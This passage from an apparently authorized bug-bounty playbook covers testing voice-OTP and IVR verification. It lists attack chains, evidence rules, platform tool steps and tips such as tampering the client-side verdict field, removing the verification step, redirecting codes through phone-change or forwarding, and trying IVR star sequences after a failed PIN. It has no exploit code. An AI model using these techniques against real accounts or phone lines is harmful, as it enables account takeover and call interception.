| Voicemail interception | Weak or default mailbox PIN, code deposited in the mailbox, then session or reset | High when the mailbox protection is the only gate |
| Re-enrollment bypass | Adding or replacing the number without old-number proof, then the next challenge goes to the attacker line | High |
| Fallback downgrade | Voice falls back to an email mailbox or a number the attacker added, then ATO | Medium to high |
| Number normalization split | A variant reaches another account context or skips an enrollment check | High when it reaches another principal |
| IVR line management | The IVR changes forwarding or voicemail state without the account PIN | Medium to high |
| Caller-ID branch | The IVR treats the asserted identity as authenticated and reaches line data or a state change | Medium |
| DTMF replay | A captured digit string completes a second action, account or call | Medium to high |
| Support workflow bypass | The helpdesk resets on request with no verification | High, process finding |
| Decorative voice step | The protected action is reachable with the voice step removed because the session was never marked unverified | High |

Name the chain in the report title. A single raw request that looks like a body swap is not the
impact; the impact is the account whose session it produced.

## Evidence bar

The recorder's minimum for a voice-OTP or IVR bypass:

- The flow map, with the endpoint pair and the protected action, plus the field that decides
  the verdict and where it lives.
- The accepted bypass, raw: the request pair (baseline and bypass) or the two authorized call
  transcripts, and the IVR or server response each produced.
- The protected action completed after the bypass, read from the server: the reset completed,
  the session issued, the phone changed, the forwarding set. The response body is the proof,
  not the fact that the request returned 200.
- The two principals when the claim is cross-account: account A's challenge and account B's
  acceptance, with ids, and the evidence that B's data was not otherwise reachable.
- The authorization record for both numbers: masked in the report body, full value only inside
  the recorded fact, with the owner and the engagement reference.
- The call count, the code count, and the delivery window observed, so the program can judge
  the test's cost and reproducibility.
- The negative control: the unmodified flow rejected the same submission, and the second test
  account was unaffected until the bypass ran.
- The exact bypass condition when a guard exists: the field name, the channel, the format
  variant, the enrollment step, or the client flag.

Rejected as evidence: a screenshot of a client on the success screen; a 200 with no server-side
effect; a code you received on your own number with no second principal; a recording with no
transcript and no flow map; "the IVR said the account balance"; a forwarding change you set on
your own line with no authorization defect; an enumeration table with no takeover; and any
claim you did not perform. No live OTP, full number, voicemail PIN or credential in the report
body: mask the number to the last four digits and keep the raw value in the evidence store.

## Platform execution path

1. `chain-building` with `vulnclass="voice-otp-bypass"` before the first request. It returns
   the chain skeleton and the proof bar for this class; use `text` when the name does not
   resolve, and `family="telecom"` to see the sibling skills that own adjacent surfaces.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the voice channel
   host and that telecom assets are bounty eligible; `action="detail"` for the scope summary and
   asset samples. It deliberately does not return policy text, so the test-number authorization
   comes from the program page and is written into a fact, not inferred from this tool.
3. `obsidra_test_account` with `action="plan"` and `host` (or `signup_url`) before registration;
   `action="register"` with `max_accounts=2` and `roles` for account A and account B; `role`
   names the purpose; `action="list"` for ids and `action="reveal"` with `reveal=true` only when
   a login needs the credential; `action="email_check"` with `subject_contains`, `link_regex` or
   `otp_regex` to read a fallback-channel code; `action="delete"` when the engagement ends. This
   tool manages mailboxes and credentials, not phone numbers: the test lines are program-supplied
   and are never invented or borrowed from recon.
4. `traffic_search` with `host`, `contains="verif"` or `contains="voice"` and
   `body_contains="voice"`, `limit` at most 10, paging with `page`, to locate the start and
   check endpoints and the `Set-Cookie` that carries the unverified session; `traffic_get` with
   the row `id` for the raw pair; `traffic_blob` with the `hash` when the body was truncated.
   If the voice leg is not proxied, the operator's call transcript is attached as a note and
   the HTTP half stays in traffic.
5. `browser_session` with `action="open"` for the lease, `action="navigate"` with `url` for the
   account and self-care pages, `action="checkpoint"` before and after a login,
   `action="screenshot"` for protected evidence, and `action="har"` to import the tester's
   captured HAR into recorded traffic so the voice calls have an HTTP context.
6. `recon_run` with `source="wayback"` or `source="commoncrawl"` and `target` for retired voice,
   IVR and enrollment endpoints that the current UI no longer calls; `resume` continues a
   paged run. Retired verification endpoints are a common source of a second, weaker path.
7. `js_pipeline` for the client branch that reads the verdict, the flag names, and the number
   normalization helpers in the bundle; the gate field you read there is the field Test 3
   tampers.
8. `insert_assets` with one `endpoint` asset per action: `url`, `method`, and `params` shaped as
   `{location: "body"|"query"|"header", name, value, type}`. Add the app or service row when the
   host is new to the task.
9. `record_fact` once per verdict: `summary` is the conclusion, `detail` carries the flow map,
   the field and the bypass condition, `evidence` is one line with the status, size and body hash
   for baseline and bypass, `confidence` is `observed` or `inferred`, and `facts[]` batches the
   matrix rows when they belong together. Record the authorization for the test line in the
   same fact set.
10. `report_finding` with `vulnclass="voice-otp-bypass"`, a `name` that is class plus endpoint
    within 96 characters, `severity`, `summary`, `evidence` (the pair, the protected action and
    the call counts), `description` (root cause in deliverable prose, no tool narration),
    `impact` (whose session or data moved), `remediation`, `asset_ids`, `intent_id` and
    `traffic_refs` with roles `baseline`, `proof`, `verification` and `supporting`.
11. `bind_finding_traffic` with the standalone `finding_id` and the verified `traffic_refs`;
    then `get_finding_traffic` and `update_finding_report` with the `evidence_version` actually
    read. Run `list_findings` or `list_task_findings` first so the same root cause is not filed
    twice under a different route. Run `honeypot_check` before a long registration or call
    loop. Use `update_finding_escalation` and `confirm_finding_escalation` when a chained hop
    raises the impact, and `add_task_hint` when the work has to continue in another task.

## Corpus basis

The public write-up corpus has no direct voice-IVR case, so the table cites the records whose
mechanism transfers and states exactly what each establishes here.

| Id | What it establishes here |
|---|---|
| `synack-052` | The OTP verdict is returned to the client and never persisted server-side; the client branches on a field, so tampering the failed response advances the flow. This is Test 3, and the diff method in its discovery is the pair script above. |
| `synack-031` | The same research framed as a trust boundary: the server hands the client a response and trusts what comes back. It is the sentence that turns a field flip into a class definition. |
| `synack-017` | The server decides how to verify a credential, and client-supplied fields (`type` on `scode`, an empty password accepted) move that decision. The voice analogue is `channel`, `purpose` or `fallback` choosing the verification path in Test 2 and Test 7. |
| `synack-019` | The reset token returned in the reset response, and a two-request reset flow where the second request mails a password. The email fallback in Test 7 is the same shape: the response or the enrollment state carries the factor. |
| `synack-049` | A server-returned privilege flag (`is_active`) that the client flips and the server then reads for a write decision. Test 3 and Test 7 look for the same client-supplied authorization flag. |
| `synack-036` | Mass assignment: the UI never sends the field, the binder accepts it. The phone-change endpoints in Test 7 accept fields the enrollment form does not send (`primary`, `verified`, a hidden number). |
| `synack-057` | A structured field treated as pre-sanitized, with a parser differential inside it. Phone and E.164 fields are the same trap, and Test 8 is that differential applied to the number spelling. |
| `vendor-013` | An authorization predicate reads a stale shadow copy instead of the source of truth, so the check is satisfiable from the attacker's default state. Re-enrollment and forwarding reads in Test 6 and Test 7 are where a shadow enrollment state shows up. |
| `vendor-016` | Identity asserted by the caller in a field the server treats as proof (a GUID in the certificate subject). A caller-ID or ANI branch in Test 4 is the same self-asserted identity mistake. |
| `given-004` | A rejected value is still handled before the verdict, so a negative response is not proof that nothing happened. Apply it to IVR PIN resets and code checks: the error path may still have side effects. |
| `synack-066` | A sibling endpoint from an older flow accepts the same object without the ownership check, minted a session for the victim. Test 1 and `recon_run` hunt exactly those retired voice and enrollment routes. |

## Pro tips

1. Diff valid against invalid responses before anything else; the client branch is usually one
   field, and that field is the whole class.
2. Test the phone-change endpoint before the code endpoint. Moving where the code goes is
   cheaper and more common than breaking the code.
3. Try removing the verification step entirely: many flows validate only when the parameter is
   present, and absent is an accepted state.
4. Read the number normalization code in the bundle. Every place that trims, prefixes or
   formats a number is a candidate split.
5. Forwarding, simultaneous ring and voicemail notifications are the interception surface;
   they require the carrier portal, which is often a weaker login than the app.
6. When the IVR's own menu is the factor, try the management star sequences after a failed
   PIN: some IVRs fall through to the menu instead of disconnecting.
7. Check the retry counter across calls, not only inside one call. A counter that resets with
   each challenge is a measured fact and usually the enabler.
8. Voice codes are often shorter than SMS codes and read aloud; a transcript search for digit
   runs is faster than listening.
9. Ask whether the protected action has a second path with no voice step: an API, a mobile
   endpoint, a support form. A bypass is not needed if the step is decorative.
10. Check the logout and session-reset behavior after a successful voice check: a verified flag
    that survives logout is a durable bypass.
11. When a fallback mailbox is involved, use `obsidra_test_account` with `otp_regex` rather than
    guessing which number in the mail is the code.
12. Keep a per-hypothesis call budget and write it down. A finding that cost the program a
    hundred calls reads worse than one that cost three.
13. Restore the test line's forwarding, voicemail and number state, and mention the restore in
    the evidence; a test that leaves a line misconfigured is a process risk.
14. Report the flow map and the bypass condition even when the impact is medium; the program
    needs the map to fix every path, not just the one you proved.

## Summary

Voice OTP is not a cryptographic control; it is a workflow that assumes the line, the code and
the session all belong to one person. Break any of the three and the second factor collapses.
The procedure is: map the flow, prove the challenge reaches the authorized line, test whether
the verdict is server-side, test whether the code is bound, test where the code can be
redirected, and only then chain it to a session or a reset on a second test account. Every step
runs on program-provided lines, inside a written call budget, with the authorization recorded
before the first call and the test line restored at the end.
